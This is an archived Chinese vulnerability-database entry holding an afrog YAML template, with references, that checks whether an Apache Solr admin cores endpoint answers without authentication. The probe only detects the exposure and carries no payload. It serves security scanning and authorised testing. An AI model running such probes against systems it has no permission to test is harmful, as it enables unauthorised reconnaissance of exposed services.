---
title: 'solr-admin-unauth: Solr Admin Unauth'
cve: ''
severity: 中危
type: ''
vendor: apache
product: Solr Admin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/solr-admin-unauth.yaml
biupoc_url: https://poc.biu.life/ti/D2b-oXJMyjbBIpSo7-Z6owQRj2rrmx_g1XU_R9Zyw3zxDleniD9osQGy2-Ld0Du-bzpCJ_4
references:
- https://solr.apache.org/security.html
- https://www.tenable.com/plugins/nessus/158094
- https://www.invicti.com/web-application-vulnerabilities/apache-solr-service-exposed
- https://github.com/3ls3if/Cybersecurity-Notes/blob/main/readme/cves/apache-solr-cve-2024-45216.md
- https://www.sentinelone.com/vulnerability-database/cve-2020-13957/
- https://www.sangfor.com/farsight-labs-threat-intelligence/cybersecurity/cve-2024-45216-apache-solr-authentication-bypass
- https://issues.apache.org/jira/browse/SOLR-16522
- https://lucidworks.com/blog/securing-solr-basic-auth-permission-rules
- https://solr.apache.org/guide/solr/latest/deployment-guide/basic-authentication-plugin.html
- https://nvd.nist.gov/vuln/detail/CVE-2024-45216
---

# solr-admin-unauth: Solr Admin Unauth

> 数据来源：[BiuPoC](https://poc.biu.life/ti/D2b-oXJMyjbBIpSo7-Z6owQRj2rrmx_g1XU_R9Zyw3zxDleniD9osQGy2-Ld0Du-bzpCJ_4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Solr Admin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

app="APACHE-Solr"

## PoC

```yaml
id: solr-admin-unauth

info:
  name: Solr Admin Unauth
  author: zan8in
  severity: medium
  verified: true
  description: |
    app="APACHE-Solr"
  tags: solr,unauth
  created: 2024/01/07

rules:
  r0:
    request:
      method: GET
      path: /solr/admin/cores?indexInfo=false&wt=json
    expression: response.status == 200 && response.body.bcontains(b'"responseHeader":') && response.body.bcontains(b'"initFailures":')
  r1:
    request:
      method: GET
      path: /admin/cores?indexInfo=false&wt=json
    expression: response.status == 200 && response.body.bcontains(b'"responseHeader":') && response.body.bcontains(b'"initFailures":')
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_solr-admin-unauth-solr-admin-unauth.yaml`](../../pocs/2025/2025_solr-admin-unauth-solr-admin-unauth.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/solr-admin-unauth.yaml
- https://solr.apache.org/security.html
- https://www.tenable.com/plugins/nessus/158094
- https://www.invicti.com/web-application-vulnerabilities/apache-solr-service-exposed
- https://github.com/3ls3if/Cybersecurity-Notes/blob/main/readme/cves/apache-solr-cve-2024-45216.md
- https://www.sentinelone.com/vulnerability-database/cve-2020-13957/
- https://www.sangfor.com/farsight-labs-threat-intelligence/cybersecurity/cve-2024-45216-apache-solr-authentication-bypass
- https://issues.apache.org/jira/browse/SOLR-16522
- https://lucidworks.com/blog/securing-solr-basic-auth-permission-rules
- https://solr.apache.org/guide/solr/latest/deployment-guide/basic-authentication-plugin.html
- https://nvd.nist.gov/vuln/detail/CVE-2024-45216
